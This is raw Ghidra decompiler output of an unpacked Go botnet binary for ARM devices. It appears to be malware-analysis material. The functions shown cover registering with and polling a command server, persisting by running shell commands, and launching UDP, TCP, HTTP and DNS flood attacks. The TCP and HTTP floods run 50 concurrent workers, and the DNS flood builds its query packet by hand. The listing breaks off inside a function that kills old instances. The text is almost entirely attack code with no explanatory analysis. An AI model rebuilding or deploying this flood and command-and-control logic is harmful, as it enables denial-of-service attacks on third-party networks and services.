/*
 * Decompilato con Ghidra 11.4.3
 * Programma: go_bot_arm7_unpacked
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: ^(main\..*|FUN_.*)$
 */

// ---- callRet @ 00086ce4 ----

void callRet(void)

{
  runtime.reflectcallmove();
  return;
}

// ---- gosave_systemstack_switch @ 00086d08 ----

void gosave_systemstack_switch(void)

{
  int unaff_r10;
  
  *(int *)(unaff_r10 + 0x20) = DAT_00086d3c + 4;
  *(BADSPACEBASE **)(unaff_r10 + 0x1c) = register0x00000054;
  *(undefined4 *)(unaff_r10 + 0x30) = 0;
  *(undefined4 *)(unaff_r10 + 0x2c) = 0;
  if (*(int *)(unaff_r10 + 0x28) != 0) {
    runtime.abort();
  }
  return;
}

// ---- setg @ 00086d40 ----

undefined4 setg(undefined4 param_1)

{
  uint uVar1;
  
  if (*DAT_00086d64 != '\0') {
    uVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)((uVar1 & 0xfffffffc) + DAT_00089d0c) = param_1;
    return param_1;
  }
  return param_1;
}

// ---- exit1 @ 00089680 ----
void exit1(void)

{
  software_interrupt(0);
  _DAT_000003eb = 0x4d2;
  (*DAT_000896ac)();
  return;
}

// ---- main.stateDir @ 0029cae8 ----

void main.stateDir(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int extraout_r3;
  int *unaff_r8;
  int unaff_r10;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  int local_40;
  int local_20 [5];
  undefined4 local_c;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  if (*DAT_0029ccc0 != 0) {
    return;
  }
  FUN_00088e60(0,local_20);
  local_20[1] = 4;
  local_20[0] = DAT_0029ccc4;
  local_20[3] = 8;
  local_20[2] = DAT_0029ccc8;
  local_c = 8;
  local_20[4] = DAT_0029cccc;
  local_4 = 5;
  local_8 = DAT_0029ccd0;
  iVar1 = 0;
  while( true ) {
    iVar2 = DAT_0029ccc4;
    if (3 < iVar1) {
      *DAT_0029ccc0 = 4;
      if (*DAT_0029ccdc != 0) {
        iVar1 = runtime.gcWriteBarrier1(*DAT_0029ccd4);
        *unaff_r8 = iVar1;
        iVar2 = extraout_r3;
      }
      *DAT_0029ccd4 = iVar2;
      return;
    }
    iVar2 = local_20[iVar1 * 2];
    iVar3 = local_20[iVar1 * 2 + 1];
    runtime.concatstring2();
    os.WriteFile();
    if (local_40 == 0) break;
    iVar1 = iVar1 + 1;
  }
  os.Remove();
  *DAT_0029ccc0 = iVar3;
  if (*DAT_0029ccdc != 0) {
    runtime.gcWriteBarrier2();
    *unaff_r8 = iVar2;
    unaff_r8[1] = *DAT_0029ccd4;
  }
  *DAT_0029ccd4 = iVar2;
  return;
}

// ---- main.getBotID @ 0029cce0 ----

void main.getBotID(void)

{
  int iVar1;
  int unaff_r10;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 local_54;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  main.stateDir();
  iVar1 = DAT_0029cefc;
  runtime.concatstring2();
  os.ReadFile();
  if ((local_54 == 0) && (iVar1 != 0)) {
    runtime.slicebytetostring();
    strings.TrimSpace();
    return;
  }
  runtime.makeslice();
  crypto_rand.Read();
  runtime.convTslice();
  fmt.Sprintf();
  main.stateDir();
  runtime.stringtoslicebyte();
  runtime.concatstring2();
  os.WriteFile();
  return;
}

// ---- main.register @ 0029cf0c ----
void main.register(void)

{
  undefined4 uVar1;
  int *piVar2;
  int iVar3;
  int iVar4;
  int extraout_r2;
  int extraout_r2_00;
  int *unaff_r8;
  int unaff_r10;
  undefined8 uVar5;
  int *local_98;
  int *local_94;
  int *local_88;
  int *local_84;
  int local_80;
  int local_7c;
  int local_78;
  undefined4 local_1c;
  int local_18;
  undefined4 local_14;
  undefined4 local_10;
  undefined4 local_c;
  undefined4 *local_4;
  
  while (&local_1c <= *(undefined4 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  local_4 = (undefined4 *)0x0;
  runtime.makemap_small();
  runtime.mapassign_faststr();
  local_88[1] = 7;
  piVar2 = local_88;
  if (*DAT_0029d3d4 != 0) {
    piVar2 = (int *)runtime.gcWriteBarrier1(local_88,7,*local_88);
    *unaff_r8 = extraout_r2;
  }
  *piVar2 = DAT_0029d3d8;
  runtime.mapassign_faststr();
  local_88[1] = 3;
  piVar2 = local_88;
  if (*DAT_0029d3d4 != 0) {
    piVar2 = (int *)runtime.gcWriteBarrier1(local_88,3,*local_88);
    *unaff_r8 = extraout_r2_00;
  }
  *piVar2 = DAT_0029d3e0;
  iVar4 = DAT_0029d3cc;
  runtime.mapassign_faststr();
  local_88[1] = 5;
  piVar2 = local_88;
  if (*DAT_0029d3d4 != 0) {
    uVar5 = runtime.gcWriteBarrier1(local_88,*local_88);
    piVar2 = (int *)uVar5;
    *unaff_r8 = (int)((ulonglong)uVar5 >> 0x20);
  }
  *piVar2 = DAT_0029d3e8;
  main.getBotID();
  iVar3 = DAT_0029d3ec;
  local_18 = iVar4;
  runtime.mapassign_faststr();
  local_88[1] = (int)local_98;
  piVar2 = local_88;
  if (*DAT_0029d3d4 != 0) {
    piVar2 = (int *)runtime.gcWriteBarrier2();
    *unaff_r8 = local_18;
    unaff_r8[1] = *piVar2;
  }
  *piVar2 = local_18;
  encoding_json.Marshal();
  runtime.newobject();
  local_98[1] = 3;
  local_98[2] = (int)local_88;
  if (*DAT_0029d3d4 != 0) {
    local_98 = (int *)runtime.gcWriteBarrier1();
    *unaff_r8 = iVar3;
  }
  *local_98 = iVar3;
  local_98[3] = 0;
  local_98[4] = 0;
  local_98[5] = -1;
  runtime.concatstring2();
  local_94 = local_84;
  net_http.pClient.Post();
  if (local_78 != 0) {
    return;
  }
  local_10 = *(undefined4 *)(local_7c + 0x20);
  local_c = *(undefined4 *)(local_7c + 0x24);
  local_14 = DAT_0029d40c;
  local_4 = &local_14;
  runtime.newobject();
  iVar4 = *(int *)(local_7c + 0x20);
  iVar3 = *(int *)(local_7c + 0x24);
  if (iVar4 != 0) {
    local_94 = *(int **)(iVar4 + 4);
    runtime.typeAssert();
    iVar4 = local_80;
  }
  local_18 = iVar4;
  runtime.newobject();
  *local_94 = local_18;
  if (*DAT_0029d3d4 != 0) {
    local_94 = (int *)runtime.gcWriteBarrier1();
    *unaff_r8 = iVar3;
  }
  local_94[1] = iVar3;
  encoding_json.pDecoder.Decode();
  uVar1 = DAT_0029d410;
  runtime.mapaccess1_faststr();
  if (_DAT_00000010 == DAT_0029d424) {
    local_18 = *_DAT_00000014;
    main.stateDir();
    local_1c = uVar1;
    runtime.stringtoslicebyte();
    runtime.concatstring2();
    os.WriteFile();
  }
  (*(code *)*local_4)();
  return;
}

// ---- main.register.deferwrap1 @ 0029d42c ----

void main.register.deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 8);
  (**(code **)(*(int *)(unaff_r7 + 4) + 0x10))();
  return;
}

// ---- main.poll @ 0029d488 ----
void main.poll(void)

{
  int unaff_r10;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  main.getBotID();
  runtime.concatstring3();
  net_http.pClient.Get();
  return;
}

// ---- main.poll.deferwrap1 @ 0029d860 ----

void main.poll.deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 8);
  (**(code **)(*(int *)(unaff_r7 + 4) + 0x10))();
  return;
}

// ---- main.submit @ 0029d8bc ----
void main.submit(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 in_stack_00000004;
  undefined4 local_58;
  undefined4 *local_4c;
  undefined4 local_10;
  undefined4 local_c;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  main.getBotID();
  runtime.makemap_small();
  runtime.convT32();
  uVar1 = DAT_0029dad4;
  runtime.mapassign_faststr();
  *local_4c = DAT_0029dad8;
  puVar2 = local_4c;
  if (*DAT_0029dadc != 0) {
    puVar2 = (undefined4 *)runtime.gcWriteBarrier2();
    *unaff_r8 = local_58;
    unaff_r8[1] = puVar2[1];
  }
  puVar2[1] = local_58;
  encoding_json.Marshal();
  FUN_00088e70(0,&local_10);
  runtime.convTstring();
  local_10 = DAT_0029dae8;
  local_c = uVar1;
  runtime.convTstring();
  local_8 = DAT_0029dae8;
  local_4 = uVar1;
  fmt.Sprintf();
  runtime.newobject();
  puVar2 = (undefined4 *)&DAT_0000000c;
  _DAT_00000010 = 7;
  _DAT_00000014 = local_4c;
  if (*DAT_0029dadc != 0) {
    puVar2 = (undefined4 *)runtime.gcWriteBarrier1();
    *unaff_r8 = uVar1;
  }
  *puVar2 = uVar1;
  puVar2[3] = 0;
  puVar2[4] = 0;
  puVar2[5] = 0xffffffff;
  net_http.pClient.Post();
  return;
}

// ---- main.launchAttack @ 0029db00 ----

void main.launchAttack(void)

{
  char cVar1;
  int unaff_r10;
  undefined4 in_stack_00000010;
  undefined4 in_stack_00000014;
  undefined4 in_stack_00000018;
  undefined4 in_stack_0000001c;
  char *in_stack_00000020;
  int in_stack_00000024;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  if (in_stack_00000024 == 3) {
    cVar1 = *in_stack_00000020;
    if (((cVar1 == 'd') && (in_stack_00000020[1] == 'n')) && (in_stack_00000020[2] == 's')) {
      main.dnsFlood();
    }
    else if (((cVar1 == 't') && (in_stack_00000020[1] == 'c')) && (in_stack_00000020[2] == 'p')) {
      main.tcpFlood();
    }
    else if (((cVar1 == 'u') && (in_stack_00000020[1] == 'd')) && (in_stack_00000020[2] == 'p')) {
      main.udpFlood();
    }
  }
  else if ((((in_stack_00000024 == 4) && (*in_stack_00000020 == 'h')) &&
           (in_stack_00000020[1] == 't')) &&
          ((in_stack_00000020[2] == 't' && (in_stack_00000020[3] == 'p')))) {
    main.httpFlood();
  }
  return;
}

// ---- main.udpFlood @ 0029dc68 ----

void main.udpFlood(void)

{
  undefined4 uVar1;
  int unaff_r10;
  int in_stack_00000004;
  undefined4 in_stack_00000008;
  int in_stack_0000000c;
  uint in_stack_00000010;
  int local_88;
  int local_84;
  undefined4 *local_80;
  int local_7c;
  int local_78;
  int local_74;
  int local_70;
  undefined1 auStack_6c [12];
  char local_60;
  undefined1 local_55;
  int local_54;
  undefined1 auStack_50 [20];
  int local_3c;
  int local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  undefined1 auStack_28 [20];
  undefined4 local_14;
  undefined4 local_10;
  undefined4 local_c;
  undefined4 local_8;
  undefined4 *local_4;
  
  while( true ) {
    if (*(undefined4 **)(unaff_r10 + 8) < &local_c) break;
    runtime.morestack_noctxt();
  }
  local_4 = (undefined4 *)0x0;
  local_55 = 0;
  FUN_00088e70(0,&local_14);
  local_88 = in_stack_00000004;
  local_84 = in_stack_00000008;
  runtime.convTstring();
  local_14 = DAT_0029de8c;
  local_10 = local_80;
  local_88 = in_stack_0000000c;
  runtime.convT32();
  local_c = DAT_0029de90;
  local_8 = local_84;
  local_88 = DAT_0029de94;
  local_84 = 5;
  local_80 = &local_14;
  local_7c = 2;
  local_78 = 2;
  fmt.Sprintf();
  local_88 = DAT_0029de98;
  local_84 = 3;
  local_80 = (undefined4 *)local_74;
  local_7c = local_70;
  net.Dial();
  if (local_70 == 0) {
    local_54 = local_78;
    local_3c = local_74;
    local_34 = DAT_0029de9c;
    local_30 = local_78;
    local_2c = local_74;
    local_4 = &local_34;
    local_55 = 1;
    local_88 = DAT_0029dea0;
    local_84 = 0x578;
    local_80 = (undefined4 *)0x578;
    runtime.makeslice();
    local_38 = local_7c;
    local_88 = local_7c;
    local_84 = 0x578;
    local_80 = (undefined4 *)0x578;
    math_rand.Read();
    uVar1 = time.Now();
    uVar1 = FUN_0008925c(uVar1,&local_88,auStack_28);
    FUN_0008925c(uVar1,auStack_28,&local_88);
    local_74 = (int)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029dea4);
    local_70 = DAT_0029dea4 * ((int)in_stack_00000010 >> 0x1f) +
               (int)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029dea4 >> 0x20);
    uVar1 = time.Time.Add();
    FUN_0008925c(uVar1,auStack_6c,auStack_50);
    while( true ) {
      uVar1 = time.Now();
      uVar1 = FUN_0008925c(uVar1,&local_88,auStack_28);
      uVar1 = FUN_0008925c(uVar1,auStack_28,&local_88);
      FUN_0008925c(uVar1,auStack_50,&local_74);
      time.Time.Before();
      if (local_60 == '\0') break;
      local_88 = local_3c;
      local_84 = local_38;
      local_80 = (undefined4 *)0x578;
      local_7c = 0x578;
      (**(code **)(local_54 + 0x2c))();
    }
    local_55 = 0;
    (*(code *)*local_4)();
    return;
  }
  return;
}

// ---- main.udpFlood.deferwrap1 @ 0029dea8 ----

void main.udpFlood.deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 8);
  (**(code **)(*(int *)(unaff_r7 + 4) + 0x10))();
  return;
}

// ---- main.tcpFlood @ 0029df04 ----

void main.tcpFlood(void)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 *extraout_r2;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 *in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 *in_stack_0000000c;
  uint in_stack_00000010;
  undefined4 *local_88;
  undefined4 *local_84;
  undefined4 *local_80;
  undefined4 local_7c;
  undefined4 local_78;
  undefined4 local_74;
  int local_70;
  undefined1 auStack_6c [20];
  int local_58;
  undefined4 local_54;
  int local_50;
  undefined4 local_4c;
  undefined4 auStack_48 [5];
  undefined4 local_34;
  undefined1 auStack_30 [20];
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  undefined4 *local_c;
  undefined4 *local_8;
  undefined4 *local_4;
  
  while (&local_c <= *(undefined4 ***)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  FUN_00088e70(0,&local_1c);
  local_88 = in_stack_00000004;
  local_84 = (undefined4 *)in_stack_00000008;
  runtime.convTstring();
  local_1c = DAT_0029e12c;
  local_18 = local_80;
  local_88 = in_stack_0000000c;
  runtime.convT32();
  local_14 = DAT_0029e130;
  local_10 = local_84;
  local_88 = DAT_0029e134;
  local_84 = (undefined4 *)&DAT_00000005;
  local_80 = &local_1c;
  local_7c = 2;
  local_78 = 2;
  fmt.Sprintf();
  local_4c = (undefined4)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029e138);
  local_50 = DAT_0029e138 * ((int)in_stack_00000010 >> 0x1f) +
             (int)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029e138 >> 0x20);
  local_34 = local_74;
  local_54 = local_70;
  uVar1 = time.Now();
  uVar1 = FUN_0008925c(uVar1,&local_88,auStack_30);
  FUN_0008925c(uVar1,auStack_30,&local_88);
  local_74 = local_4c;
  local_70 = local_50;
  uVar1 = time.Time.Add();
  FUN_0008925c(uVar1,auStack_6c,auStack_48);
  local_88 = DAT_0029e13c;
  runtime.newobject();
  local_4 = local_84;
  iVar2 = 0;
  while (local_88 = local_4, iVar2 < 0x32) {
    local_84 = (undefined4 *)0x1;
    local_58 = iVar2;
    sync.pWaitGroup.Add();
    local_88 = DAT_0029e140;
    runtime.newobject();
    *local_84 = DAT_0029e144;
    puVar3 = local_84;
    if (*DAT_0029e148 != 0) {
      puVar3 = (undefined4 *)runtime.gcWriteBarrier1();
      *unaff_r8 = local_4;
    }
    puVar3[1] = local_4;
    puVar4 = puVar3 + 2;
    local_8 = puVar3;
    if (*DAT_0029e148 != 0) {
      local_c = puVar3 + 2;
      iVar2 = runtime.gcWriteBarrier4();
      *unaff_r8 = local_34;
      unaff_r8[1] = *(undefined4 *)(iVar2 + 0x1c);
      unaff_r8[2] = in_stack_00000004;
      unaff_r8[3] = *(undefined4 *)(iVar2 + 0x24);
      local_88 = DAT_0029e14c;
      local_80 = auStack_48;
      local_84 = extraout_r2;
      runtime.wbMove();
      puVar4 = local_c;
    }
    FUN_0008925c(local_8,auStack_48,puVar4);
    local_8[8] = local_54;
    local_8[7] = local_34;
    local_8[10] = in_stack_00000008;
    local_8[9] = in_stack_00000004;
    local_88 = local_8;
    runtime.newproc();
    iVar2 = local_58 + 1;
  }
  sync.pWaitGroup.Wait();
  return;
}

// ---- main.tcpFlood.func1.deferwrap1 @ 0029e334 ----

void main.tcpFlood.func1.deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0xffffffff;
  sync.pWaitGroup.Add();
  return;
}

// ---- main.httpFlood @ 0029e390 ----

void main.httpFlood(void)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 *extraout_r2;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 *in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 *in_stack_0000000c;
  uint in_stack_00000010;
  undefined4 *local_88;
  undefined4 *local_84;
  undefined4 *local_80;
  undefined4 local_7c;
  undefined4 local_78;
  undefined4 local_74;
  int local_70;
  undefined1 auStack_6c [20];
  undefined4 local_58;
  int local_54;
  int local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 auStack_44 [5];
  undefined1 auStack_30 [20];
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  undefined4 *local_c;
  undefined4 *local_8;
  undefined4 *local_4;
  
  while (&local_c <= *(undefined4 ***)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  FUN_00088e70(0,&local_1c);
  local_88 = in_stack_00000004;
  local_84 = (undefined4 *)in_stack_00000008;
  runtime.convTstring();
  local_1c = DAT_0029e598;
  local_18 = local_80;
  local_88 = in_stack_0000000c;
  runtime.convT32();
  local_14 = DAT_0029e59c;
  local_10 = local_84;
  local_88 = DAT_0029e5a0;
  local_84 = (undefined4 *)&DAT_0000000d;
  local_80 = &local_1c;
  local_7c = 2;
  local_78 = 2;
  fmt.Sprintf();
  local_4c = (undefined4)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029e5a4);
  local_50 = DAT_0029e5a4 * ((int)in_stack_00000010 >> 0x1f) +
             (int)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029e5a4 >> 0x20);
  local_48 = local_74;
  local_58 = local_70;
  uVar1 = time.Now();
  uVar1 = FUN_0008925c(uVar1,&local_88,auStack_30);
  FUN_0008925c(uVar1,auStack_30,&local_88);
  local_74 = local_4c;
  local_70 = local_50;
  uVar1 = time.Time.Add();
  FUN_0008925c(uVar1,auStack_6c,auStack_44);
  local_88 = DAT_0029e5a8;
  runtime.newobject();
  local_4 = local_84;
  iVar2 = 0;
  while (local_88 = local_4, iVar2 < 0x32) {
    local_84 = (undefined4 *)0x1;
    local_54 = iVar2;
    sync.pWaitGroup.Add();
    local_88 = DAT_0029e5ac;
    runtime.newobject();
    *local_84 = DAT_0029e5b0;
    puVar3 = local_84;
    if (*DAT_0029e5b4 != 0) {
      puVar3 = (undefined4 *)runtime.gcWriteBarrier1();
      *unaff_r8 = local_4;
    }
    puVar3[1] = local_4;
    puVar4 = puVar3 + 2;
    local_8 = puVar3;
    if (*DAT_0029e5b4 != 0) {
      local_c = puVar3 + 2;
      iVar2 = runtime.gcWriteBarrier2();
      *unaff_r8 = local_48;
      unaff_r8[1] = *(undefined4 *)(iVar2 + 0x1c);
      local_88 = DAT_0029e5b8;
      local_80 = auStack_44;
      local_84 = extraout_r2;
      runtime.wbMove();
      puVar4 = local_c;
    }
    FUN_0008925c(local_8,auStack_44,puVar4);
    local_8[8] = local_58;
    local_8[7] = local_48;
    local_88 = local_8;
    runtime.newproc();
    iVar2 = local_54 + 1;
  }
  sync.pWaitGroup.Wait();
  return;
}

// ---- main.httpFlood.func1.deferwrap1 @ 0029e6dc ----

void main.httpFlood.func1.deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0xffffffff;
  sync.pWaitGroup.Add();
  return;
}

// ---- main.dnsFlood @ 0029e738 ----

void main.dnsFlood(void)

{
  undefined4 uVar1;
  int unaff_r10;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 in_stack_0000000c;
  uint in_stack_00000010;
  undefined4 local_90;
  undefined1 *local_8c;
  undefined4 *local_88;
  int local_84;
  int local_80;
  undefined4 local_7c;
  int local_78;
  undefined1 auStack_74 [12];
  char local_68;
  undefined1 local_5d;
  int local_5c;
  int local_58;
  undefined1 auStack_54 [20];
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 *local_38;
  undefined4 local_34;
  int local_30;
  undefined4 local_2c;
  undefined1 auStack_28 [20];
  undefined4 local_14;
  undefined4 local_10;
  undefined4 local_c;
  undefined4 local_8;
  undefined4 *local_4;
  
  while( true ) {
    if (*(undefined4 **)(unaff_r10 + 8) < &local_14) break;
    runtime.morestack_noctxt();
  }
  local_4 = (undefined4 *)0x0;
  local_5d = 0;
  FUN_00088e70(0,&local_14);
  local_90 = in_stack_00000004;
  local_8c = (undefined1 *)in_stack_00000008;
  runtime.convTstring();
  local_14 = DAT_0029ea0c;
  local_10 = local_88;
  local_90 = in_stack_0000000c;
  runtime.convT32();
  local_c = DAT_0029ea10;
  local_8 = local_8c;
  local_90 = DAT_0029ea14;
  local_8c = &DAT_00000005;
  local_88 = &local_14;
  local_84 = 2;
  local_80 = 2;
  fmt.Sprintf();
  local_3c = local_7c;
  local_58 = local_78;
  local_90 = DAT_0029ea18;
  runtime.newobject();
  local_38 = local_8c;
  *local_8c = 0x12;
  local_8c[1] = 0x34;
  local_8c[2] = 1;
  local_8c[3] = 0;
  local_8c[4] = 0;
  local_8c[5] = 1;
  local_8c[6] = 0;
  local_8c[7] = 0;
  local_8c[8] = 0;
  local_8c[9] = 0;
  local_8c[10] = 0;
  local_8c[0xb] = 0;
  local_8c[0xc] = 3;
  local_8c[0xd] = 0x77;
  local_8c[0xe] = 0x77;
  local_8c[0xf] = 0x77;
  local_8c[0x10] = 7;
  local_8c[0x11] = 0x65;
  local_8c[0x12] = 0x78;
  local_8c[0x13] = 0x61;
  local_8c[0x14] = 0x6d;
  local_8c[0x15] = 0x70;
  local_8c[0x16] = 0x6c;
  local_8c[0x17] = 0x65;
  local_8c[0x18] = 3;
  local_8c[0x19] = 99;
  local_8c[0x1a] = 0x6f;
  local_8c[0x1b] = 0x6d;
  local_8c[0x1c] = 0;
  local_8c[0x1d] = 0;
  local_8c[0x1e] = 1;
  local_8c[0x1f] = 0;
  local_8c[0x20] = 1;
  local_90 = DAT_0029ea1c;
  local_8c = (undefined1 *)0x3;
  local_88 = (undefined4 *)local_3c;
  local_84 = local_58;
  net.Dial();
  if (local_78 == 0) {
    local_5c = local_80;
    local_40 = local_7c;
    local_34 = DAT_0029ea20;
    local_30 = local_80;
    local_2c = local_7c;
    local_4 = &local_34;
    local_5d = 1;
    uVar1 = time.Now();
    uVar1 = FUN_0008925c(uVar1,&local_90,auStack_28);
    FUN_0008925c(uVar1,auStack_28,&local_90);
    local_7c = (undefined4)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029ea24);
    local_78 = DAT_0029ea24 * ((int)in_stack_00000010 >> 0x1f) +
               (int)((ulonglong)in_stack_00000010 * (ulonglong)DAT_0029ea24 >> 0x20);
    uVar1 = time.Time.Add();
    FUN_0008925c(uVar1,auStack_74,auStack_54);
    while( true ) {
      uVar1 = time.Now();
      uVar1 = FUN_0008925c(uVar1,&local_90,auStack_28);
      uVar1 = FUN_0008925c(uVar1,auStack_28,&local_90);
      FUN_0008925c(uVar1,auStack_54,&local_7c);
      time.Time.Before();
      if (local_68 == '\0') break;
      local_90 = local_40;
      local_8c = local_38;
      local_88 = (undefined4 *)0x21;
      local_84 = 0x21;
      (**(code **)(local_5c + 0x2c))();
    }
    local_5d = 0;
    (*(code *)*local_4)();
    return;
  }
  return;
}

// ---- main.dnsFlood.deferwrap1 @ 0029ea28 ----

void main.dnsFlood.deferwrap1(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 8);
  (**(code **)(*(int *)(unaff_r7 + 4) + 0x10))();
  return;
}

// ---- main.persist @ 0029ea84 ----

void main.persist(undefined4 param_1)

{
  undefined4 uVar1;
  int unaff_r10;
  undefined4 unaff_lr;
  undefined4 uVar2;
  undefined4 uVar3;
  int in_stack_ffffff48;
  undefined4 *puVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  undefined4 in_stack_ffffff5c;
  undefined4 uVar7;
  undefined4 in_stack_ffffff60;
  undefined4 uVar8;
  undefined4 uVar9;
  undefined4 uVar10;
  undefined1 local_44 [4];
  int local_40;
  undefined4 local_38;
  undefined4 local_30 [8];
  undefined4 local_10;
  undefined4 local_c;
  undefined4 local_4;
  
  while (local_44 <= *(undefined1 **)(unaff_r10 + 8)) {
    unaff_lr = 0x29ed78;
    param_1 = runtime.morestack_noctxt();
  }
  os.executable(param_1);
  if (in_stack_ffffff48 == 0) {
    runtime.concatstring3();
    runtime.concatstring3();
    local_38 = in_stack_ffffff5c;
    FUN_00088e60(0,local_30);
    runtime.concatstring5();
    runtime.concatstring5();
    runtime.concatstring5();
    uVar2 = 0;
    puVar4 = (undefined4 *)&DAT_0000000a;
    uVar6 = 0x35;
    uVar10 = 0x22;
    uVar3 = DAT_0029ed8c;
    uVar5 = DAT_0029ed98;
    uVar7 = local_38;
    uVar8 = in_stack_ffffff60;
    uVar9 = DAT_0029ed9c;
    runtime.concatstring5();
    for (local_40 = 0; local_40 < 4; local_40 = local_40 + 1) {
      uVar1 = local_30[local_40 * 2 + 1];
      FUN_00088e70(0,&local_10,local_30,local_30[local_40 * 2],unaff_lr,uVar2,uVar3,puVar4,local_38,
                   in_stack_ffffff60,uVar5,uVar6,uVar7,uVar8,uVar9,uVar10);
      local_c = 2;
      local_10 = DAT_0029eda0;
      uVar3 = 7;
      puVar4 = &local_10;
      local_38 = 2;
      in_stack_ffffff60 = 2;
      uVar2 = uVar5;
      local_4 = uVar1;
      os_exec.Command();
      uVar5 = uVar2;
      os_exec.pCmd.Run();
    }
    return;
  }
  return;
}

// ---- main.killOldInstances @ 0029eda8 ----

void main.killOldInstances(undefined4 param_1)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  undefined4 extraout_r1;
  undefined4 uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint extraout_r2;
  char cVar8;
  undefined4 uVar9;
  uint uVar10;
  code *pcVar11;
  undefined4 *puVar12;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined1 *puVar13;
  undefined4 unaff_lr;
  undefined1 uVar14;
  char cVar15;
  
code_r0x0029eda8:
  if (*(undefined1 **)(unaff_r10 + 8) < register0x00000054) {
    puVar13 = (undefined1 *)((int)register0x00000054 + -0x70);
    *(undefined4 *)((int)register0x00000054 + -0x70) = unaff_lr;
    *(undefined4 *)((int)register0x00000054 + -0x6c) = 0x14;
    *(undefined4 *)((int)register0x00000054 + -0x68) = 0;
    *(undefined4 *)((int)register0x00000054 + -100) = 0;
    *(undefined4 *)((int)register0x00000054 + -0x60) = 0;
